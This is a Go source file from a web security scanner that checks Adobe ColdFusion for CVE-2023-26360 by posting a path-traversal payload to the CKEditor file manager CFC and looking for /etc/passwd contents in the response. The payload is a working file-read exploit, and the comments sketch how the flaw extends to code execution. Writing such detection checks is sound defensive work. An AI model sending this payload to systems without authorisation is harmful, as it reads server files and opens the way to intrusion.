package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ColdFusion{}) }

const ruleColdFusionInclude = "app.coldfusion.cve-2023-26360"

// coldFusionCFC is a CFC every ColdFusion install serves (CKEditor's file
// manager, under /cf_scripts/), the one the public reports use.
const coldFusionCFC = "/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc"

// ColdFusion checks Adobe ColdFusion for CVE-2023-26360 (2018 Update 15
// and earlier, 2021 Update 5 and earlier): a CFC request with
// _cfclient=true deserializes _variables, whose _metadata.classname names
// a file ColdFusion then includes, ../ allowed, for anyone: it reads the
// server's files, and runs CFML written into one (its logs). Exploited
// widely (CISA KEV).
//
// It posts the file manager's CFC _variables whose classname is
// ../../../../../../../../etc/passwd: the file's root line in the answer
// is the finding. A read. Update 6 answers ColdFusion's error page.
type ColdFusion struct{}

func (ColdFusion) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.coldfusion",
		Name: "Adobe ColdFusion file inclusion (CVE-2023-26360)",
		Description: "Posts ColdFusion's CKEditor file manager CFC, with _cfclient=true, _variables naming " +
			"../../etc/passwd as the class: the file in the answer means anyone reads (and includes) the server's files.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "coldfusion", "java", "lfi", "rce"},
		Rules:         []string{ruleColdFusionInclude},
	}
}

func (ColdFusion) Run(ctx context.Context, env *engine.Env) error {
	endpoint := env.Target.ResolveReference(&url.URL{Path: coldFusionCFC, RawQuery: "method=foo&_cfclient=true"}).String()
	vars := `{"_metadata":{"classname":"../../../../../../../../etc/passwd"}}`
	form := url.Values{"_variables": {vars}}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "_variables=" + vars
	ev.Highlight = string(m)
	ev.Data = map[string]string{"shown": "the CFC, asked with _cfclient=true, included the file its _variables named as a " +
		"class (../../etc/passwd) and answered it"}
	env.Emit(finding.Finding{RuleID: ruleColdFusionInclude, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "_variables", ParameterIn: "body"}, Evidence: ev})
	return nil
}
